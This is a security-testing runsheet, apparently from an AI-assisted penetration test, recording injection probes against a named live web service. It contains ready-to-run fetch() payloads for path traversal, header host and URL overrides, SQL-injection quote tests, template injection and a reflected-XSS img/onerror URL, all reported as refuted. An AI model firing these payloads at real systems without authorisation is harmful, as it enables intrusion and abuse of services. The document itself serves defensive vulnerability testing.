# Runsheet — clutch per-param / per-header injection sweep (net-new only)

**Date:** 2026-12-16 · **Target:** `clutch.instant-gaming.com` (Go stdlib net/http · Railway · Cloudflare)
**Origin of ask:** operator — "test injections on each single param in clutch, all POST/GET/PUT, any req, any header."
**Method:** desk workflow `wf_ed462abf-864` (inventory → 6 class hunters → adversarial dedup/Floor gate). Zero target traffic by the workflow.

> **TIER 1 FIRED 2026-12-16 (operator "Fire Tier 1"; built-in browser, origin-clean, paced ≥2.6s) → ALL THREE REFUTED. No finding.** Evidence: `evidence/clutch-tier1-fire-2026-12-16/RESULTS.md`.
> - **P-01** sha256 traversal → `404 artifact_not_found` byte-identical to baseline, no redirect/path/key leak. Content-addressed. REFUTED.
> - **P-02** X-Forwarded-Host → `updates/check` body byte-identical (1570 B), host not reflected into `artifact.url`; `cf-cache-status: DYNAMIC`. REFUTED — the one non-nil-impact lane is closed.
> - **P-06** `env` → `422 validation_failed {env: must be development or production}` = `oneof` enum, validated pre-query (inventory's "no validator" was wrong). REFUTED; reconfirms validate-before-query architecture.
> - **P-10** `/invite?code=` reflected-XSS (fired 2026-12-16) → markup payload CF-WAF-blocked at edge (403, no x-railway), but plain-marker check reached origin (200, 2316 B identical to baseline, marker NOT reflected) ⇒ query param not reflected server-side; static page, client reads `code` from `location.hash` (safe). REFUTED — the only text/html reflection sink is closed.
> **TIER 2 FIRED 2026-12-16 (operator "Fire Tier 2"; built-in browser, paced ≥2.6s) → 5 REFUTED, 2 blocked-by-control. No finding.** Evidence: `evidence/clutch-tier2-fire-2026-12-16/RESULTS.md`.
> - **P-03/P-04** X-Original-URL / X-Rewrite-URL → CF-WAF edge-block (403, no x-railway); origin unreached ⇒ blocked-by-control, effectively closed externally.
> - **P-05** channel dup-key HPP → 200 identical stable release (first-wins, no validate-vs-use split). REFUTED.
> - **P-07** `app_version='` → 422 semver. **P-12** `installation_id='` → 422 uuid. Both pre-query/pre-lookup. REFUTED.
> - **P-08** `os_version={{7*7}}` → 200 byte-identical, no eval/reflection (JSON CT). REFUTED.
> - **P-09** `X-Forwarded-Proto: http` → artifact.url scheme stays https (server-fixed). REFUTED.
> ⇒ validate-before-query confirmed across 4 go-playground rules (charset/oneof/semver/uuid); header primitives not-reflected or CF-blocked.
> **P-11 FIRED 2026-12-16 → REFUTED.** `{names:["portal'"]}` → 200, same Portal id 71 as baseline (+1 byte = echoed `query` field, JSON-encoded, no exec context), no SQL error. Parameterized/tokenized; nil impact (public mirror).
> **⛳ ALL 12 STAGED PROBES FIRED — 10 refuted at app, 2 CF-edge blocked-by-control, ZERO findings. Runsheet complete.** Authed /v1 matrix stays invite-code-gated (IG declined).

## How to fire (Floor — do not deviate)
- **Browser only.** Navigate the **built-in browser pane** to an origin-reachable clutch page (`https://clutch.instant-gaming.com/invite`) and fire each probe as a **same-origin `fetch(..., {credentials:'omit'})`** from its console. Automated/curl clients hit the **CF 403 host-block**; routing around it is bot-evasion = Floor-barred.
- **Pace ≥ 2.5 s, single-shot, stop-on-429** (app rate-limiter is real: `429 retry-after ~4s`). If a probe returns the CF `403 "you have been blocked"` HTML (no `x-railway-*`/`x-hikari-trace`) → origin unreached, **stop** (flag is sticky, hours-scale).
- **Benign only.** One single-variable variant per probe. Never `alert/confirm/prompt`; no exfil; no destructive write; do **not** fetch the 175 MB artifact or follow an R2 signed-URL redirect.
- Capture raw req/resp (HAR) for **baseline and confirm** before judging. Body-diff rule: a hit needs a **body** delta, not a status change alone.

---

## TIER 1 — fire first (non-nil impact ceiling, outcome genuinely open)

### P-01 · `sha256` path handler — traversal/path-confusion  `[traversal-lfi]`
The only content-addressed, R2-backed, file-indexing unauth param on the whole surface. Only ever read *functionally* (real hex → installer); the path *handling* was never traversal-fired.
```js
// baseline (well-formed-but-absent 64-hex)
await fetch('/v1/updates/artifacts/0000000000000000000000000000000000000000000000000000000000000000',{credentials:'omit'}).then(r=>r.text())
// >=2.5s later — confirm (encoded ../../releases replacing the hex segment)
await fetch('/v1/updates/artifacts/%2e%2e%2f%2e%2e%2freleases',{credentials:'omit'}).then(r=>r.text())
```
**Oracle** — REFUTE = `400/422 invalid-sha` OR `404 artifact_not_found` byte-identical to baseline (content-addressed/parameterized). CONFIRM = leaks a filesystem path, R2 bucket/object key, storage-backend error, or serves anything other than `artifact_not_found`. If a `3xx` to `*.r2.cloudflarestorage.com` appears → **record the `Location` header only and STOP** (do not follow, do not download).

### P-02 · `X-Forwarded-Host` → `artifact.url` reflection  `[header-crlf-cache]`
`updates/check` is the one unauth GET emitting an absolute self-URL the Clutch client later trusts for download. Host-reset refutation does **not** transfer (that was the 409-disabled email flow).
```js
// baseline B0 — capture body w/ artifact.url=https://clutch.instant-gaming.com/...
await fetch('/v1/updates/check?version=1.0.0&platform=windows&channel=stable',{credentials:'omit'}).then(r=>r.text())
// >=2.5s later — confirm (single injected header, non-resolving placeholder host)
await fetch('/v1/updates/check?version=1.0.0&platform=windows&channel=stable',{credentials:'omit',headers:{'X-Forwarded-Host':'cc-canary-7f3a2.example'}}).then(r=>r.text())
```
**Oracle** — CONFIRM = `artifact.url` host rewritten to `cc-canary-7f3a2.example`. REFUTE = body byte-identical to B0. **Escalation rung (only if reflected):** re-GET with NO injected header, read `cf-cache-status`; clean body still carrying the canary = **cache-poisoning of the client-trusted update feed** (high impact). Two GETs max, ≥2.5 s apart.

### P-06 · `env` — unvalidated config query param  `[server-query]`
The one unauth-200 config param with **no** charset/semver/uuid/oneof validator noted → most likely to reach a query untouched (unlike charset-guarded `channel`).
```js
// baseline
await fetch('/v1/client/config?app_version=1.1.1&installation_id=2cfcf1cd-f1ff-489a-a8df-7b7d7434c466&platform=windows&arch=x64&channel=stable',{credentials:'omit'}).then(r=>r.text())
// >=2.5s later — confirm (add env with one trailing single-quote)
await fetch('/v1/client/config?app_version=1.1.1&installation_id=2cfcf1cd-f1ff-489a-a8df-7b7d7434c466&platform=windows&arch=x64&channel=stable&env=prod%27',{credentials:'omit'}).then(r=>r.text())
```
**Oracle** — REFUTE = 200 byte-identical (literal/ignored) OR 422 (env is validated → same pre-query posture). CONFIRM = `500`/DB-shaped error/differential config body → `env` reaches an interpolated query. Hand a confirm to a dedicated SQLi ladder.

---

## TIER 2 — architecture-settling / primitive probes (strong prior = refute; each settles a class in one shot)

### P-03 · `X-Original-URL` whole-path override  `[header-crlf-cache]`
```js
await fetch('/v1/__xo_probe',{credentials:'omit'}).then(r=>r.text())                                             // baseline → 404 route-miss JSON
await fetch('/v1/__xo_probe',{credentials:'omit',headers:{'X-Original-URL':'/v1/auth/providers'}}).then(r=>r.text()) // confirm
```
**Oracle** — CONFIRM = body becomes the `/v1/auth/providers` JSON (edge honoured a path override → ACL/path-confusion primitive). REFUTE = still 404 route-miss (Go mux routes on the real request line).

### P-04 · `X-Rewrite-URL` whole-path override  `[header-crlf-cache]`
```js
await fetch('/v1/__xr_probe',{credentials:'omit'}).then(r=>r.text())
await fetch('/v1/__xr_probe',{credentials:'omit',headers:{'X-Rewrite-URL':'/v1/auth/providers'}}).then(r=>r.text())
```
**Oracle** — CONFIRM = body becomes `/v1/auth/providers` JSON. REFUTE = still 404. (Distinct proxy grammar from P-03.)

### P-05 · query-string HPP on `channel` (validate-vs-use split)  `[massassign-hpp-type]`
Only JSON-body dup-keys were refuted (Batch D); query-string HPP was never fired.
```js
await fetch('/v1/updates/check?version=1.0.0&platform=windows&channel=stable',{credentials:'omit'}).then(r=>r.text())
await fetch('/v1/updates/check?version=1.0.0&platform=windows&channel=stable&channel=sta%27ble',{credentials:'omit'}).then(r=>r.text())
```
**Oracle** — ESCALATE = `404 unknown_channel` (validator read the valid first value, lookup consumed the metachar second value = **validate/use divergence**). REFUTE = 200 identical `stable` (first-wins both). `422 {channel:is invalid}` = whole-slice validation (no split).

### P-07 · `app_version` SEMVER validator-order oracle  `[server-query]`
`channel` proved only the **charset** rule rejects pre-query; the semver rule's ordering was never established. Settles `app_version`/`version` across client/config + updates/check + notifications + telemetry + diagnostics at once.
```js
await fetch('/v1/client/config?app_version=1.1.1%27&installation_id=2cfcf1cd-f1ff-489a-a8df-7b7d7434c466&platform=windows&arch=x64&channel=stable',{credentials:'omit'}).then(r=>r.text())
```
**Oracle** — REFUTE = `422` naming `app_version` (semver rejects pre-query). CONFIRM = any 200/500/differential (metachar reached the query).

### P-08 · `os_version` template/command + reflection  `[template-cmd-ssrf]`
The one free-ish `updates/check` string with unknown validator posture. `{{7*7}}` doubles as the reflection probe.
```js
await fetch('/v1/updates/check?version=1.1.1&platform=windows&arch=x64&channel=stable&installation_id=<throwaway-uuid>&os_version=10.0.19045',{credentials:'omit'}).then(r=>r.text())
await fetch('/v1/updates/check?version=1.1.1&platform=windows&arch=x64&channel=stable&installation_id=<throwaway-uuid>&os_version=%7B%7B7*7%7D%7D',{credentials:'omit'}).then(r=>r.text())
```
**Oracle** — CONFIRM = `49` reflected anywhere, or template/500 error = template/command sink. REFUTE-by-validator = `422` naming `os_version`. REFUTE-by-nil = 200 byte-identical. (Response CT is `application/json` → verbatim echo is **not** an XSS exec context.)

### P-09 · `X-Forwarded-Proto` scheme-downgrade into `artifact.url`  `[header-crlf-cache]`
```js
await fetch('/v1/updates/check?version=1.0.0&platform=windows&channel=stable',{credentials:'omit',headers:{'X-Forwarded-Proto':'http'}}).then(r=>r.text())
```
**Oracle** — CONFIRM = the body's absolute-URL scheme flips `https`→`http` (client-download downgrade primitive). REFUTE = scheme unchanged / identical to B0.

### P-10 · `/invite?code=` server-side reflected XSS  `[reflected-xss]`
`/invite` is one of only two `text/html` server-rendered surfaces. All prior invite work was JSON-API SQLi/NoSQL on `POST /v1/invitations/check` — a different sink. Query-param reflection into the invite HTML was never tested.
```
top-level browser navigation (NOT fetch):
https://clutch.instant-gaming.com/invite?code=%22%3E%3Cimg%20src%3Dx%20onerror%3Dconsole.log('ig-rxss-INV-7391')%3E
```
**Oracle** — CONFIRM = marker lands **unencoded** in HTML body/attribute, CT `text/html`, `console.log` fires. REFUTE = absent / entity-encoded / dropped / non-html CT. If the page proves static/output-encoded, **do not iterate encodings**.

### P-12 · `installation_id` UUID validator-order oracle  `[server-query]`
Used as a lookup key across client/config + updates/check + notifications. One probe settles the uuid class **and** subsumes the installation_id path-traversal payload (a traversal string is just another non-UUID → same pre-lookup 422).
```js
await fetch('/v1/client/config?app_version=1.1.1&installation_id=2cfcf1cd-f1ff-489a-a8df-7b7d7434c466%27&platform=windows&arch=x64&channel=stable',{credentials:'omit'}).then(r=>r.text())
```
**Oracle** — REFUTE = `422` naming `installation_id` (uuid rejects pre-lookup). CONFIRM = 200/500/differential.

---

## TIER 3 — fire only to answer the "every param" ask (nil impact ceiling)

### P-11 · `POST /v1/games/resolve` `names[]` array-element SQLi  `[server-query]`
Batch array-resolver fired only functionally; distinct code path from the refuted single-value `search q`. Backing store = public IGDB mirror → **nil impact ceiling even if confirmed**.
```js
await fetch('/v1/games/resolve',{method:'POST',credentials:'omit',headers:{'Content-Type':'application/json'},body:JSON.stringify({names:['portal']})}).then(r=>r.text())
await fetch('/v1/games/resolve',{method:'POST',credentials:'omit',headers:{'Content-Type':'application/json'},body:JSON.stringify({names:["portal'"]})}).then(r=>r.text())
```
**Oracle** — REFUTE = byte-identical 200 Portal/IGDB record (literal/tokenized) or 422. CONFIRM (escalate to SQLi ladder) = 500/DB-shaped error/different record set/any store or query name. **Do not fan out payloads.**

---

## DROPPED (15) — with reason (no silent cap)
- **gate-6 unconfirmable (blind write-sinks):** `diagnostics/crashes reports[]` single-quote + `{{7*7}}`; `telemetry/events` free-text; `X-Forwarded-For` blind log/telemetry sink — no readable oracle, state-change into IG-internal tooling, cannot distinguish vuln from hardened.
- **Floor-unfireable via fetch():** `Referer` / `User-Agent` / `Host` reflection on `/invite` — forbidden header names fetch() cannot set.
- **subsumed (one-variant-per-reason):** installation_id `../../etc/passwd` → settled by P-12 uuid oracle; `/healthz`-based X-Rewrite-URL → P-04; `os_version` `<img>` reflection → P-08; resolve `<img>` → no HTML exec context (JSON).
- **volume cap / low-EV:** `platform` oneof oracle (settled by P-07+P-12); resolve `{{7*7}}` + array→scalar type-confusion (nil-impact public mirror); `X-Host` (fire only if P-02 stripped); `/v1/games/{id}/artwork` traversal (refuted int-parent, nil impact); `desktop/start redirect_port` int-coercion (negligible impact); X-Forwarded-Host cache rung-2 (folded into P-02 ladder).

## Coverage note (verifier, honest)
Genuinely-new ground is thin — ~15–20% net-new injectable/header surface over the refuted ledger, probable yield **near-zero confirmed findings** with a small tail-risk on **P-02** (XFH→artifact.url reflection→cache-poisoning) and **P-01** (sha256 path handler). The 4 validator-class oracles (P-05/07/08/12 + P-06) have a strong prior of `422`/byte-identical refute — their value is **settling the validate-vs-query ordering app-wide in a handful of shots**, not an expected hit. Everything authed (`/v1/me/*`, `/v1/cloud/*` BOLA, `PATCH settings` mass-assign, licensing double-spend, share `reports.reason` stored-XSS) stays **invite-code-gated** (IG declined to issue one) and is unreachable this pass.
